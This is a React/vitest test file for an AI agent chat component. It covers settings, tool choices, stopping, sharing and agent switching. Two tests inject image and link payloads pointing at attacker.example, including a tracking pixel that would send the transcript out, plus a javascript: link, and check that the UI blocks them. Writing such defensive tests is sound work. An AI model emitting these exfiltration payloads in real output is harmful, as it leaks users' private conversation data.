// @vitest-environment happy-dom

import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { useState } from "react";
import { AppRuntimeProvider, createRouteHref, type RuntimeViewAs } from "@angee/ui";
import { testDataResource, testQueryField, testResourceQuery } from "@angee/metadata/testing";
import { afterEach, describe, expect, test, vi } from "vitest";
import { ACP_SOURCES_META_KEY } from "../acp-log";
import { FakeAcpAgent } from "../acp-test-agent";
import { createAcpTestProviders, type AcpProviderOptions } from "../acp-test-providers";

import type { AgentRosterItem } from "../documents";
import { AgentChat } from "./AgentChat";
import { AgentChatterPane } from "./AgentChatterPane";

const transport = vi.hoisted(() => ({ open: vi.fn() }));
vi.mock("../acp-transport", async (original) => ({
  ...await original<typeof import("../acp-transport")>(), openAcpTransport: transport.open,
}));
const disposals: Array<() => void> = [];
afterEach(() => { cleanup(); disposals.splice(0).forEach((dispose) => dispose()); });

function native(agent = new FakeAcpAgent(1), options: AcpProviderOptions = {}) {
  const providers = createAcpTestProviders(agent, agent.version, options);
  disposals.push(() => agent.close(), providers.clearClients);
  transport.open.mockImplementation(agent.open);
  return { Provider: providers.Provider, agent };
}

const props = {
  agentId: "agt_1",
  sessionId: "ase_1",
  view: { kind: "record", type: "notes/note", sqid: "nte_1" },
} as const;

describe("agent chat composition", () => {
  test("Settings opened from conversation options returns focus there on Escape", async () => {
    const { Provider } = native();
    render(<Provider><AppRuntimeProvider runtime={{}}><AgentChat draftSurface="dock" {...props} sessionId={undefined} /></AppRuntimeProvider></Provider>);
    const options = await screen.findByRole("button", { name: "Conversation options" });
    fireEvent.click(options);
    fireEvent.click(await screen.findByRole("menuitem", { name: "Session settings" }));
    const dialog = await screen.findByRole("dialog", { name: "Session settings" });
    await waitFor(() => expect(screen.queryByRole("menu")).toBeNull());
    await waitFor(() => expect(dialog.contains(document.activeElement)).toBe(true));
    fireEvent.keyDown(document.activeElement!, { key: "Escape" });
    await waitFor(() => expect(screen.queryByRole("dialog")).toBeNull());
    await waitFor(() => expect(document.activeElement).toBe(options));
  });

  test("general chat settings omit the view and context inspector", async () => {
    const renderPrompt = vi.fn(async () => "Unexpected context");
    const { Provider } = native(undefined, { renderPrompt });
    render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
    await screen.findByPlaceholderText("Message the agent…");
    expect(screen.queryByText("Current view")).toBeNull();
    expect(screen.queryByRole("button", { name: "Attach current view" })).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "Conversation options" }));
    fireEvent.click(await screen.findByRole("menuitem", { name: "Session settings" }));
    const dialog = await screen.findByRole("dialog", { name: "Session settings" });
    expect(dialog.textContent).toContain("MCP servers");
    expect(dialog.textContent).not.toContain("System context");
    expect(dialog.textContent).toContain("Model");
    expect(dialog.textContent).not.toContain("View");
    expect(renderPrompt).not.toHaveBeenCalled();
  });

  test.each([1, 2] as const)("ACP v%s saves model and tool choices for the current conversation", async (version) => {
    const agent = new FakeAcpAgent(version);
    agent.initialConfigOptions = [
      { id: "model", type: "select", category: "model", name: "Model", currentValue: "_agent_default", options: [
        { value: "_agent_default", name: "Agent default (Model A)" }, { value: "imodel-2", name: "Model B" },
      ] },
      { id: "tool:mtl_read", type: "boolean", category: "_angee_tools", name: "Read journal", currentValue: true },
      { id: "tool:mtl_search", type: "boolean", category: "_angee_tools", name: "Search knowledge", currentValue: true },
    ];
    const { Provider } = native(agent, { sessionBootstrap: { session_id: null } });
    const onSessionCreated = vi.fn();
    const chat = (sessionId?: string | null) => <Provider>
      <AgentChat draftSurface="dock" agentId="agt-1" sessionId={sessionId} onSessionCreated={onSessionCreated} />
    </Provider>;
    const openOptions = () => fireEvent.click(screen.getByRole("button", { name: "Conversation options" }));
    const choose = (option: HTMLElement) => {
      fireEvent.pointerDown(option, { pointerType: "mouse", button: 0 });
      fireEvent.click(option);
    };
    async function openSettings() {
      openOptions();
      fireEvent.click(await screen.findByRole("menuitem", { name: "Session settings" }));
      return within(await screen.findByRole("dialog", { name: "Session settings" }));
    }
    const mounted = render(chat());
    await screen.findByPlaceholderText("Message the agent…");
    if (version === 1) {
      expect(agent.initializedV1[0]?.clientCapabilities?.session?.configOptions?.boolean).toEqual({});
    }
    openOptions();
    fireEvent.click(await screen.findByRole("menuitem", { name: "New conversation" }));
    await waitFor(() => expect(onSessionCreated).toHaveBeenCalledExactlyOnceWith("s-1", "new", null));
    expect(agent.configChanges).toHaveLength(0);

    const settings = await openSettings();
    const model = await settings.findByRole("combobox", { name: "Model" });
    expect(model.textContent).toContain("Agent default (Model A)");
    fireEvent.click(model);
    choose(await screen.findByRole("option", { name: "Model B" }));
    await waitFor(() => expect(agent.configChanges[0]).toMatchObject({ sessionId: "s-1", configId: "model", value: "imodel-2" }));
    await waitFor(() => expect(model.textContent).toContain("Model B"));

    fireEvent.click(settings.getByRole("combobox", { name: "Choose tools" }));
    fireEvent.change(await screen.findByLabelText("Search tools"), { target: { value: "journal" } });
    const selectedTool = await screen.findByRole("option", { name: "Read journal" });
    expect(screen.queryByRole("option", { name: "Search knowledge" })).toBeNull();
    expect(selectedTool.getAttribute("aria-selected")).toBe("true");
    let acknowledge!: () => void;
    const pending = new Promise<void>((resolve) => { acknowledge = resolve; });
    agent.beforeConfigChange = () => pending;
    choose(selectedTool);
    await waitFor(() => expect(agent.configChanges[1]).toMatchObject({
      sessionId: "s-1", configId: "tool:mtl_read", type: "boolean", value: false,
    }));
    expect(selectedTool.getAttribute("aria-selected")).toBe("true");
    await act(async () => { acknowledge(); await pending; });

    mounted.unmount();
    const reopened = render(chat("s-1"));
    await screen.findByPlaceholderText("Message the agent…");
    const restored = await openSettings();
    expect((await restored.findByRole("combobox", { name: "Model" })).textContent).toContain("Model B");
    fireEvent.click(restored.getByRole("combobox", { name: "Choose tools" }));
    expect((await screen.findByRole("option", { name: "Read journal" })).getAttribute("aria-selected")).toBe("false");
    expect(screen.getByRole("option", { name: "Search knowledge" }).getAttribute("aria-selected")).toBe("true");

    let finishLate!: () => void;
    const late = new Promise<void>((resolve) => { finishLate = resolve; });
    agent.beforeConfigChange = () => late;
    choose(screen.getByRole("option", { name: "Read journal" }));
    await waitFor(() => expect(agent.configChanges[2]).toMatchObject({ sessionId: "s-1", value: true }));
    reopened.rerender(chat(null));
    expect(restored.queryByRole("combobox", { name: "Model" })).toBeNull();
    expect(restored.queryByRole("combobox", { name: "Choose tools" })).toBeNull();
    await act(async () => { finishLate(); await late; });
    expect(restored.queryByText("Model B")).toBeNull();
    const otherId = agent.create("Other conversation");
    reopened.unmount();
    render(chat(otherId));
    await screen.findByPlaceholderText("Message the agent…");
    const other = await openSettings();
    expect((await other.findByRole("combobox", { name: "Model" })).textContent).toContain("Agent default (Model A)");
    fireEvent.click(other.getByRole("combobox", { name: "Choose tools" }));
    expect((await screen.findByRole("option", { name: "Read journal" })).getAttribute("aria-selected")).toBe("true");
  });

  test("the context inspector removes the old view on navigation and drops late responses", async () => {
    let resolveLate!: (text: string) => void;
    const delayed = new Promise<string>((resolve) => { resolveLate = resolve; });
    const renderPrompt = vi.fn<() => Promise<string>>()
      .mockResolvedValueOnce("Original view context")
      .mockReturnValueOnce(delayed)
      .mockResolvedValueOnce("Current view context");
    const { Provider } = native(undefined, { renderPrompt });
    const chat = (sqid: string) => <Provider><AgentChat draftSurface="dock" agentId="agt-1" view={{ ...props.view, sqid }} /></Provider>;
    const mounted = render(chat("note-original"));
    await screen.findByPlaceholderText("Message the agent…");
    fireEvent.click(screen.getByRole("button", { name: "Conversation options" }));
    fireEvent.click(await screen.findByRole("menuitem", { name: "Session settings" }));
    await screen.findByText("Original view context");

    mounted.rerender(chat("note-original"));
    expect(renderPrompt).toHaveBeenCalledOnce();
    mounted.rerender(chat("note-delayed"));
    expect(screen.queryByText("Original view context")).toBeNull();
    await waitFor(() => expect(renderPrompt).toHaveBeenCalledTimes(2));
    mounted.rerender(chat("note-current"));
    await screen.findByText("Current view context");
    await act(async () => { resolveLate("Late view context"); await delayed; });
    expect(screen.queryByText("Late view context")).toBeNull();
    expect(screen.getByText("Current view context")).toBeTruthy();
  });

  test.each(["local click on an old server", "another tab"] as const)("Stopping… stays busy until idle after %s", async (source) => {
    const { Provider, agent } = native(new FakeAcpAgent(2));
    agent.deferCancel = true;
    render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
    fireEvent.change(await screen.findByPlaceholderText("Message the agent…"), { target: { value: "Hello" } });
    fireEvent.click(screen.getByRole("button", { name: "Send" }));
    const stop = await screen.findByRole<HTMLButtonElement>("button", { name: "Stop" });
    await waitFor(() => expect(stop.disabled).toBe(false));
    if (source === "another tab") {
      await act(() => agent.update("s-1", {
        sessionUpdate: "state_update", state: "running", _meta: { angee: { turnId: "turn-m-1", stopping: true } },
      }));
    } else fireEvent.click(stop);
    const busy = await screen.findByRole<HTMLButtonElement>("button", { name: "Stopping…" });
    expect(busy.disabled).toBe(true);
    expect(busy.getAttribute("aria-busy")).toBe("true");
    expect(agent.cancels).toHaveLength(source === "another tab" ? 0 : 1);
    await act(() => agent.finish("s-1", "cancelled"));
    await waitFor(() => expect(screen.queryByRole("button", { name: "Stopping…" })).toBeNull());
  });

  test("Stop becomes available when the first prompt has a foreground turn", async () => {
    const agent = new FakeAcpAgent(2);
    agent.startWork = false;
    let completeModel!: () => void;
    const configuring = new Promise<void>((resolve) => { completeModel = resolve; });
    agent.beforeModelChange = vi.fn(() => configuring);
    const { Provider } = native(agent, { modelHandle: "alternate" });
    render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
    const input = await screen.findByPlaceholderText("Message the agent…");
    fireEvent.change(input, { target: { value: "Start working" } });
    fireEvent.click(screen.getByRole("button", { name: "Send" }));
    await waitFor(() => expect(agent.beforeModelChange).toHaveBeenCalledOnce());
    const stop = screen.getByRole<HTMLButtonElement>("button", { name: "Stop" });
    expect(stop.disabled).toBe(true);
    expect(agent.promptCalls).toBe(0);

    await act(async () => { completeModel(); await configuring; });
    await waitFor(() => expect(agent.promptCalls).toBe(1));
    expect(stop.disabled).toBe(true);
    await act(async () => { await agent.state("s-1", "running"); });
    await waitFor(() => expect(stop.disabled).toBe(false));
    fireEvent.click(stop);
    await waitFor(() => expect(agent.sessions.get("s-1")?.stopReason).toBe("cancelled"));
    await waitFor(() => expect(screen.queryByRole("button", { name: "Stop" })).toBeNull());
  });

  test("pending and active View As pause ACP and returning restores the real conversation", async () => {
    const agent = new FakeAcpAgent(2);
    const saved = await agent.history("Real conversation", "Real answer");
    const mint = vi.fn(async () => undefined);
    const { Provider } = native(agent, { mint, sessionBootstrap: { session_id: saved } });
    const person = { id: "real", name: "Real person" };
    const chat = (pending: boolean, viewAs: RuntimeViewAs["viewAs"]) => (
      <Provider>
        <AppRuntimeProvider runtime={{ auth: {
          user: person, status: "authenticated", hasRole: () => false,
          viewAs: { pending, viewAs, currentUser: person, realUser: person, viewablePeople: [], enter: vi.fn(), exit: vi.fn() },
        } }}>
          <AgentChat draftSurface="dock" agentId="agt-1" />
        </AppRuntimeProvider>
      </Provider>
    );
    const mounted = render(chat(true, null));
    await act(async () => undefined);
    expect(screen.getByRole<HTMLTextAreaElement>("textbox").disabled).toBe(true);
    expect(mint).not.toHaveBeenCalled();
    expect(agent.opened).toHaveLength(0);

    mounted.rerender(chat(false, null));
    await screen.findByText("Real answer");
    const input = await screen.findByPlaceholderText("Message the agent…");
    fireEvent.change(input, { target: { value: "Keep my draft" } });
    expect(mint).toHaveBeenCalledOnce();

    mounted.rerender(chat(true, null));
    expect(screen.getByRole<HTMLTextAreaElement>("textbox").disabled).toBe(true);
    await waitFor(() => expect(agent.peers.size).toBe(0));
    mounted.rerender(chat(false, { userId: "preview" }));
    expect(screen.getByRole<HTMLButtonElement>("button", { name: "Send" }).disabled).toBe(true);
    mounted.rerender(chat(true, { userId: "preview" }));
    expect(mint).toHaveBeenCalledOnce();

    mounted.rerender(chat(false, null));
    const ready = await screen.findByPlaceholderText<HTMLTextAreaElement>("Message the agent…");
    expect(ready).toBe(input);
    expect(ready.value).toBe("Keep my draft");
    expect(agent.restored.map(({ sessionId }) => sessionId)).toEqual([saved, saved]);
    expect(mint).toHaveBeenCalledTimes(2);
  });

  test("an explicit protocol the agent does not speak fails clearly", async () => {
    const { Provider } = native();
    render(<Provider><AppRuntimeProvider runtime={{}}><AgentChat draftSurface="dock" {...props} protocolVersion={2} /></AppRuntimeProvider></Provider>);
    expect(await screen.findByText("This agent uses an unsupported chat protocol.")).toBeTruthy();
  });
  test("the chooser in the bar switches the ACP chat to another agent", async () => {
    const { Provider } = native();
    const agents: AgentRosterItem[] = ["external", "opencode"].map((id) => ({
      agent_id: id, agent_name: id, owner_name: null, status: "running", model_handle: "",
    }));
    function Switcher() {
      const [selected, select] = useState("external");
      return <AgentChat draftSurface="dock" {...props} sessionId={undefined} agentId={selected} agents={agents} onSelectAgent={select} />;
    }
    render(
      <Provider><AppRuntimeProvider runtime={{}}>
        <Switcher />
      </AppRuntimeProvider></Provider>,
    );
    fireEvent.click(await screen.findByRole("combobox", { name: "Switch agent" }));
    const option = screen.getByRole("option", { name: /opencode/ });
    fireEvent.pointerDown(option);
    fireEvent.pointerUp(option);
    fireEvent.click(option);
    expect((await screen.findByRole("combobox", { name: "Switch agent" })).textContent).toContain("opencode");
    expect(await screen.findByRole("textbox")).toBeTruthy();
  });
});

test("a shared conversation replays for both participants and shows each participant's own controls", async () => {
  const agent = new FakeAcpAgent(2);
  const sessionId = await agent.history("Shared question", "Shared answer");
  const sessionBootstrap = { session_id: sessionId };
  const reader = native(agent, {
    canStart: false, sessionBootstrap, sessionAccess: () => ({ status: "IDLE", permissions: [] }),
  });
  const contributor = native(agent, {
    canStart: false, sessionBootstrap, sessionAccess: () => ({ status: "IDLE", permissions: ["comment", "share"] }),
  });
  const readers = render(<reader.Provider><AgentChat draftSurface="dock" agentId="agt-1" view={props.view} /></reader.Provider>);
  const contributors = render(<contributor.Provider router>
    <AgentChat draftSurface="dock" agentId="agt-1" view={props.view} />
  </contributor.Provider>);
  const readerChat = within(readers.container);
  const contributorChat = within(contributors.container);
  await readerChat.findByText("Shared answer");
  await contributorChat.findByText("Shared answer");
  expect((await readerChat.findByPlaceholderText<HTMLTextAreaElement>("Read-only conversation")).disabled).toBe(true);
  expect(readerChat.queryByRole("button", { name: "Share" })).toBeNull();
  const input = await contributorChat.findByPlaceholderText("Message the agent…");
  expect(contributorChat.getByRole("button", { name: "Share" })).toBeTruthy();
  fireEvent.change(input, { target: { value: "Continue the shared discussion" } });
  fireEvent.click(contributorChat.getByRole("button", { name: "Send" }));
  await readerChat.findByText("Continue the shared discussion");
  expect(agent.prompts.map((prompt) => prompt.sessionId)).toEqual([sessionId]);
  expect(agent.created).toHaveLength(0);
  const stop = await contributorChat.findByRole<HTMLButtonElement>("button", { name: "Stop" });
  expect(stop.disabled).toBe(true);
  fireEvent.click(readerChat.getByRole("button", { name: "Conversation options" }));
  fireEvent.click(await screen.findByRole("menuitem", { name: "Session settings" }));
  const settings = await screen.findByRole("dialog", { name: "Session settings" });
  expect(within(settings).queryByText("System context")).toBeNull();
  expect(within(settings).queryByText("MCP servers")).toBeNull();
});

test("New conversation starts an independent ACP session and keeps the earlier history", async () => {
  const { Provider, agent } = native(new FakeAcpAgent(2));
  const earlierId = await agent.history("Earlier question", "Earlier answer");
  const onSessionChange = vi.fn();
  const chat = (sessionId: string) => <Provider>
    <AgentChat draftSurface="dock" agentId="agt-1" view={props.view} sessionId={sessionId} onSessionCreated={onSessionChange} />
  </Provider>;
  const mounted = render(chat(earlierId));
  await screen.findByText("Earlier answer");

  fireEvent.change(screen.getByPlaceholderText("Message the agent…"), { target: { value: "Follow-up" } });
  fireEvent.click(screen.getByRole("button", { name: "Send" }));
  await screen.findByRole("button", { name: "Stop" });
  await waitFor(() => expect(agent.sessions.get(earlierId)?.state).toBe("running"));
  fireEvent.click(screen.getByRole("button", { name: "Conversation options" }));
  const action = await screen.findByRole<HTMLButtonElement>("menuitem", { name: "New conversation" });
  const actionDisabled = () => action.disabled || action.getAttribute("aria-disabled") === "true";
  expect(actionDisabled()).toBe(true);

  await act(async () => { await agent.finish(earlierId); });
  await waitFor(() => expect(actionDisabled()).toBe(false));
  fireEvent.click(action);

  await waitFor(() => expect(onSessionChange).toHaveBeenCalledExactlyOnceWith("s-2", "new", earlierId));
  expect(screen.queryByText("Earlier answer")).toBeNull();
  fireEvent.change(screen.getByPlaceholderText("Message the agent…"), { target: { value: "New question" } });
  fireEvent.click(screen.getByRole("button", { name: "Send" }));
  await waitFor(() => expect(agent.prompts.at(-1)?.sessionId).toBe("s-2"));

  mounted.unmount();
  render(chat(earlierId));
  await screen.findByText("Earlier answer");
  expect(screen.queryByText("New question")).toBeNull();
});

test("keyboard agent selection focuses the visible drawer trigger", async () => {
  const roster: AgentRosterItem[] = [
    { agent_id: "agt-1", agent_name: "Scout", owner_name: "Jamie Rivera", status: "running", model_handle: "" },
    { agent_id: "agt-2", agent_name: "Scout", owner_name: "Robin Park", status: "running", model_handle: "" },
  ];
  const { Provider } = native(new FakeAcpAgent(2), { agents: roster, preferredAgentId: "agt-1" });
  render(<Provider><AgentChatterPane view={props.view} /></Provider>);
  const original = await screen.findByRole("combobox", { name: "Switch agent" });
  original.focus();
  fireEvent.keyDown(original, { key: "ArrowDown" });
  const jamiesAgent = await screen.findByRole("option", { name: /Scout · Jamie Rivera/ });
  const robinsAgent = screen.getByRole("option", { name: /Scout · Robin Park/ });
  await waitFor(() => expect(document.activeElement).toBe(jamiesAgent));
  fireEvent.keyDown(jamiesAgent, { key: "ArrowDown" });
  await waitFor(() => expect(document.activeElement).toBe(robinsAgent));
  fireEvent.keyDown(robinsAgent, { key: "Enter" });

  await waitFor(() => {
    const selected = screen.getByRole("combobox", { name: "Switch agent" });
    expect(selected.textContent).toContain("Scout · Robin Park");
    expect(document.activeElement).toBe(selected);
    expect(original.closest("[hidden]")).not.toBeNull();
  });
});

test("choosing from an empty drawer transfers keyboard focus to the chat trigger", async () => {
  const roster: AgentRosterItem[] = [
    { agent_id: "agt-1", agent_name: "Scout", owner_name: null, status: "running", model_handle: "" },
    { agent_id: "agt-2", agent_name: "Ranger", owner_name: null, status: "running", model_handle: "" },
  ];
  const { Provider } = native(new FakeAcpAgent(2), { agents: roster });
  render(<Provider><AgentChatterPane view={props.view} /></Provider>);
  const chooser = await screen.findByRole("combobox", { name: "Choose an agent" });
  chooser.focus();
  fireEvent.keyDown(chooser, { key: "ArrowDown" });
  const scout = await screen.findByRole("option", { name: /Scout/ });
  await waitFor(() => expect(document.activeElement).toBe(scout));
  fireEvent.keyDown(scout, { key: "Enter" });

  const selected = await screen.findByRole("combobox", { name: "Switch agent" });
  expect(selected.textContent).toContain("Scout");
  await waitFor(() => expect(document.activeElement).toBe(selected));
});

test("the drawer retains its preferred agent lookup and sends the new resource context over ACP", async () => {
  const onPreferredAgentRead = vi.fn();
  const { Provider, agent } = native(new FakeAcpAgent(2), { preferredAgentId: "agt-1", onPreferredAgentRead });
  const nextView = { kind: "record", type: "storage/file", sqid: "fil_1" } as const;
  const drawer = (view: typeof props.view | typeof nextView) => (
    <Provider><AgentChatterPane view={view} /></Provider>
  );
  const mounted = render(drawer(props.view));
  const input = await screen.findByPlaceholderText<HTMLTextAreaElement>("Message the agent…");
  expect(onPreferredAgentRead).toHaveBeenCalledOnce();

  mounted.rerender(drawer(nextView));
  expect(screen.getByPlaceholderText("Message the agent…")).toBe(input);
  fireEvent.change(input, { target: { value: "Describe this file." } });
  const send = screen.getByRole<HTMLButtonElement>("button", { name: "Send" });
  await waitFor(() => expect(send.disabled).toBe(false));
  fireEvent.click(send);

  await waitFor(() => expect(agent.prompts[0]?._meta).toEqual({ angee: { context: nextView, idempotencyKey: expect.any(String) } }));
  expect(onPreferredAgentRead).toHaveBeenCalledOnce();
});

test("keeps one progress indicator with the foreground tool during a queued turn", async () => {
  const { Provider, agent } = native(new FakeAcpAgent(2));
  render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
  const input = await screen.findByPlaceholderText("Message the agent…");
  const send = screen.getByRole<HTMLButtonElement>("button", { name: "Send" });
  fireEvent.change(input, { target: { value: "Find the review notes" } });
  await waitFor(() => expect(send.disabled).toBe(false));
  fireEvent.click(send);
  await waitFor(() => expect(agent.sessions.get("s-1")?.state).toBe("running"));
  expect(screen.queryByText("Thinking", { selector: "summary" })).toBeNull();
  await act(async () => {
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update", toolCallId: "find", title: "Find notes", status: "in_progress",
    });
  });
  await screen.findByText("Find notes");
  expect(screen.getAllByText("Agent is thinking…")).toHaveLength(1);

  fireEvent.change(input, { target: { value: "Queued follow-up" } });
  await waitFor(() => expect(send.disabled).toBe(false));
  fireEvent.click(send);
  await waitFor(() => expect(agent.promptCalls).toBe(2));
  expect(screen.getAllByText("Agent is thinking…")).toHaveLength(1);
  await act(async () => { await agent.finish("s-1", "cancelled"); });
  expect(screen.getByText("Find notes").textContent).toContain("Interrupted");
  expect(screen.getAllByText("Agent is thinking…")).toHaveLength(1);
  await act(async () => { await agent.finish("s-1", "cancelled"); });
  await waitFor(() => expect(screen.queryByText("Agent is thinking…")).toBeNull());
  expect(screen.queryByText("Thinking", { selector: "summary" })).toBeNull();
});

test("assistant Markdown replaces remote image payloads without loading them", async () => {
  const { Provider, agent } = native(new FakeAcpAgent(2));
  const mounted = render(<Provider><AgentChat draftSurface="dock" agentId="agt-1" /></Provider>);
  const input = await screen.findByPlaceholderText("Message the agent…");
  fireEvent.change(input, { target: { value: "Show the reply" } });
  const send = screen.getByRole<HTMLButtonElement>("button", { name: "Send" });
  await waitFor(() => expect(send.disabled).toBe(false));
  fireEvent.click(send);
  await waitFor(() => expect(agent.sessions.get("s-1")?.state).toBe("running"));

  await act(async () => {
    await agent.chunk("s-1", [
      "![](https://attacker.example/markdown)",
      '<img src="http://attacker.example/raw">',
      "![](//attacker.example/protocol-relative)",
      "![](data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==)",
      '<picture><source srcset="https://attacker.example/beacon 1x"><img src="https://attacker.example/fallback"></picture>',
    ].join("\n\n"));
  });

  expect((await screen.findAllByText("[Image blocked: No description]")).length).toBeGreaterThan(0);
  expect(mounted.container.querySelector(
    'img[src^="http:"], img[src^="https:"], img[src^="//"], img[src^="data:"]',
  )).toBeNull();
  expect(mounted.container.querySelector("source[srcset]")).toBeNull();
});

test("keeps settled tool activity, sources and safe Markdown after a live or replayed turn failure", async () => {
  const resource = testDataResource("notes.Note", {
    query: testResourceQuery({ fields: { topic: testQueryField("topic") } }),
  });
  const { Provider, agent } = native(new FakeAcpAgent(2), { resources: [resource] });
  const runtime = {
    routeHref: createRouteHref([
      { name: "notes.list", path: "/notes" },
      { name: "notes.inbox", path: "/notes/inbox" },
      { name: "notes.record", path: "/notes/$id" },
      { name: "notes.redirect", path: "/notes/redirect" },
      { name: "profile", path: "/profile" },
    ]),
    routesByResource: {
      "notes.Note": {
        collection: "notes.list",
        queryCollections: ["notes.list", "notes.inbox"],
        record: { name: "notes.record", param: "id" },
      },
    },
  };
  const chat = () => <Provider><AppRuntimeProvider runtime={runtime}>
    <AgentChat draftSurface="dock" agentId="agt-1" view={props.view} />
  </AppRuntimeProvider></Provider>;
  const first = render(chat());
  const input = await screen.findByPlaceholderText("Message the agent…");
  fireEvent.change(input, { target: { value: "Find the review notes" } });
  const send = screen.getByRole<HTMLButtonElement>("button", { name: "Send" });
  await waitFor(() => expect(send.disabled).toBe(false));
  fireEvent.click(send);
  await waitFor(() => expect(agent.sessions.get("s-1")?.state).toBe("running"));

  const filter = { topic: { exact: "Summer review" } };
  await act(async () => {
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update",
      toolCallId: "note-search",
      title: "Find notes",
      status: "completed",
      rawInput: { query: "Review notes input" },
      rawOutput: { references: [{ model: "notes.Note", id: "private-note", label: "Private result" }] },
      _meta: { [ACP_SOURCES_META_KEY]: {
        references: [
          { model: "notes.Note", id: "nte_1", label: "Summer review note", pointer: "summary", href: "/wrong" },
          { model: "notes.Note", id: "..", label: "Malformed identity" },
          { model: "notes.Note", id: "new", label: "Create form sentinel" },
          { model: "notes.Note", id: "\uD800", label: "Malformed Unicode identity" },
        ],
        queries: [
          { resource: "notes.Note", label: "All matching notes", filter },
          { resource: "notes.Note", route: "notes.inbox", label: "Matching inbox notes", filter, href: "/wrong" },
          { resource: "notes.Note", route: "profile", label: "Unrelated route", filter },
          { resource: "notes.Note", route: "unknown", label: "Unknown route", filter },
          { resource: "notes.Note", route: "notes.record", label: "Record route", filter },
          { resource: "notes.Note", route: "notes.redirect", label: "Redirect without filter support", filter },
          { resource: "notes.Missing", route: "notes.inbox", label: "Unknown resource", filter },
          { resource: "notes.Note", label: "Empty filter", filter: {} },
          { resource: "notes.Note", label: "Empty Boolean filter", filter: { AND: [] } },
          { resource: "notes.Note", label: "Empty alternative", filter: { OR: [filter, {}] } },
          { resource: "notes.Note", label: "Partly invalid filter", filter: { ...filter, forbidden: { exact: "x" } } },
        ],
      } },
    });
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update",
      toolCallId: "unknown-write", title: "Save notes", status: "failed",
      _meta: { "angee/outcome": "unknown" },
    });
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update",
      toolCallId: "failed-search",
      title: "Unavailable notes",
      status: "failed",
      _meta: { [ACP_SOURCES_META_KEY]: { references: [{ model: "notes.Note", id: "nte_2", label: "Failed result" }] } },
    });
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update", toolCallId: "unfinished", title: "Scan related notes",
      status: "in_progress", rawOutput: "First page scanned",
    });
    await agent.update("s-1", {
      sessionUpdate: "tool_call_update", toolCallId: "unstarted", title: "Verify related notes", status: "pending",
    });
    await agent.update("s-1", { sessionUpdate: "agent_thought_chunk", messageId: "private-1", content: { type: "text", text: "Private thought" } });
    await agent.chunk("s-1",
      "[**Placeholder source**](#) [Empty destination]() " +
      "[Unsafe destination](javascript:void%280%29) [External document](https://example.test/notes) " +
      "![Tracking pixel](https://attacker.example/collect?private=transcript)");
  });
  const runningTool = await screen.findByText("Scan related notes", { selector: "summary" });
  expect(runningTool.textContent).toContain("In Progress");
  expect(screen.getByText("Verify related notes").textContent).toContain("Pending");

  const failure = "The model did not return a usable response.";
  await act(async () => { await agent.finish("s-1", "_angee/failed", failure); });

  async function expectSettledActivity(): Promise<void> {
    await screen.findByText(failure);
    const interrupted = screen.getByText("Scan related notes", { selector: "summary" });
    expect(screen.getByText("Save notes").textContent).toContain("Result unknown");
    expect(interrupted.textContent).toContain("Interrupted");
    fireEvent.click(interrupted);
    expect(within(interrupted.closest("details")!).getByText(/First page scanned/)).toBeTruthy();
    expect(screen.getByText("Verify related notes").textContent).toContain("Interrupted");
    const placeholder = await screen.findByText("Placeholder source");
    expect(placeholder.parentElement?.textContent).toBe("Placeholder source");
    expect(placeholder.closest("a, button")).toBeNull();
    expect(screen.getByText("Empty destination").closest("a, button")).toBeNull();
    expect(screen.getByText("Unsafe destination [blocked]").closest("a, button")).toBeNull();
    expect(screen.queryByRole("img", { name: "Tracking pixel" })).toBeNull();
    fireEvent.click(screen.getByRole("button", { name: "External document" }));
    await screen.findByText("Open external link?");
    expect(screen.getByText("https://example.test/notes")).toBeTruthy();
    fireEvent.keyDown(document, { key: "Escape" });
    await waitFor(() => expect(screen.queryByText("Open external link?")).toBeNull());

    const reference = await screen.findByRole("link", { name: "Summer review note" });
    expect(reference.getAttribute("href")).toBe("/notes/nte_1");
    expect(reference.closest("details")).toBeNull();
    const matches = [
      { label: "All matching notes", path: "/notes" },
      { label: "Matching inbox notes", path: "/notes/inbox" },
    ];
    for (const { label, path } of matches) {
      const link = screen.getByRole<HTMLAnchorElement>("link", { name: label });
      const url = new URL(link.href);
      expect(url.pathname).toBe(path);
      expect(JSON.parse(url.searchParams.get("filter")!)).toEqual({ AND: [filter] });
      expect(link.closest("details")).toBeNull();
    }
    const statusOnly = screen.getByText("Unavailable notes");
    expect(statusOnly.closest("details")).toBeNull();
    expect(statusOnly.textContent).toContain("Failed");

    const tool = screen.getByText("Find notes", { selector: "summary" });
    expect(tool.textContent).toContain("Completed");
    expect(tool.closest("details")?.open).toBe(false);
    fireEvent.click(tool);
    expect(tool.closest("details")?.open).toBe(true);
    expect(within(tool.closest("details")!).getByText(/Review notes input/)).toBeTruthy();
    expect(within(tool.closest("details")!).getByText(/Private result/)).toBeTruthy();

    const thinking = screen.getByText("Thinking", { selector: "summary" });
    expect(thinking.closest("details")?.open).toBe(false);
    fireEvent.click(thinking);
    expect(thinking.closest("details")?.open).toBe(true);
    expect(within(thinking.closest("details")!).getByText("Private thought")).toBeTruthy();
    expect(screen.getAllByRole("link")).toHaveLength(3);
  }

  await expectSettledActivity();
  first.unmount();
  render(chat());
  await expectSettledActivity();
  expect(agent.created).toHaveLength(1);
});

test("a conversation reader can check the current record without inspecting private grants", async () => {
  const agent = new FakeAcpAgent(2);
  const sessionId = await agent.history("A shared session", "An answer");
  const dataAccess = vi.fn(({ includeGrants }: { includeGrants?: boolean }) => ({
    subject: "auth/user:usr_scout", subject_type: "auth/user", subject_relation: "",
    current_view: includeGrants ? null : "DENIED" as const, grants: null, next_grant_offset: null,
  }));
  const { Provider } = native(agent, {
    sessionBootstrap: { session_id: sessionId }, canStart: false, dataAccess,
    sessionAccess: () => ({ status: "IDLE", permissions: [] }),
  });
  render(<Provider><AgentChat draftSurface="dock" agentName="Scout" agentId="agt-1" view={props.view} /></Provider>);
  await screen.findByText("The agent cannot read this record.");
